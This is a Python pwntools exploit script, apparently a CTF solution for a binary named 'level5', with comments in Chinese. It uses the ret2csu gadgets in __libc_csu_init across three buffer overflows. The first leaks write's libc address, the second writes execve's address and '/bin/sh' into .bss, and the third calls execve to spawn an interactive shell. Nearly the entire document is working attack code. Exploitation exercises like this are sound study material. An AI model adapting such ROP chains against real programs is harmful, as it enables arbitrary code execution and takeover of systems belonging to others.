#!/usr/bin/env python3
from pwn import *
from LibcSearcher import LibcSearcher

# context.log_level = 'debug'

context.binary = elf_level5 = ELF('./level5')
elf_libc = elf_level5.libc
# elf_libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

print(context.arch)
print(context.bits)
print(elf_libc.path)

got_write = elf_level5.got['write'] # write@got
got_read = elf_level5.got['read'] # read@got
addr_main = elf_level5.symbols['main'] # main@plt
bss_base = elf_level5.bss() # bss段地址
addr_csu_front = 0x400600
addr_csu_end = 0x40061A

'''
# gadget2
  400600:       4c 89 ea                mov    rdx,r13
  400603:       4c 89 f6                mov    rsi,r14
  400606:       44 89 ff                mov    edi,r15d
  400609:       41 ff 14 dc             call   QWORD PTR [r12+rbx*8]
  40060d:       48 83 c3 01             add    rbx,0x1
  400611:       48 39 eb                cmp    rbx,rbp
  400614:       75 ea                   jne    400600 <__libc_csu_init+0x40>
# gadget1
  400616:       48 83 c4 08             add    rsp,0x8
  40061a:       5b                      pop    rbx 
  40061b:       5d                      pop    rbp
  40061c:       41 5c                   pop    r12 # 函数地址
  40061e:       41 5d                   pop    r13 # = rdx 第三个参数
  400620:       41 5e                   pop    r14 # = rsi 第二个参数
  400622:       41 5f                   pop    r15 # = edi 第一个参数
  400624:       c3                      ret
'''
def csu(r12, r13, r14, r15, ret_addr):
    payload = flat([
        b'A' * 0x88,
        addr_csu_end, 
        0, # rbx 
        1, # rbp
        r12, r13, r14, r15,
        addr_csu_front,
        b'A' * 0x38,
        ret_addr
    ])
    # gdb.attach(sh)
    # pause()
    sh.sendline(payload)

sh = process('./level5')
# 第一次溢出，泄露write函数的地址
sh.recvuntil(b'Hello, World\n')
# write(1, write@got, 8) return main
csu(got_write, 8, got_write, 1, addr_main)

write_addr = u64(sh.recvn(8))
libc_base = write_addr - elf_libc.symbols['write']
execve_addr = libc_base + elf_libc.symbols['execve']
log.success('execve_addr ' + hex(execve_addr))

# 第二次溢出，利用read函数写入execve()+/bin/sh
# read(0, bss_base, 16) return main
csu(got_read, 16, bss_base, 0, addr_main)
#读取用户输入的数据到指定的bss地址,写入16个字节
sh.recvuntil(b"Hello, World\n")
sh.send(p64(execve_addr) + b'/bin/sh\x00')

# 第三次溢出，调用bss地址内的代码
sh.recvuntil(b'Hello, World\n')
# execve('/bin/sh\x00', 0, 0) return main
csu(bss_base, 0, 0, bss_base + 8, addr_main)
sh.interactive()
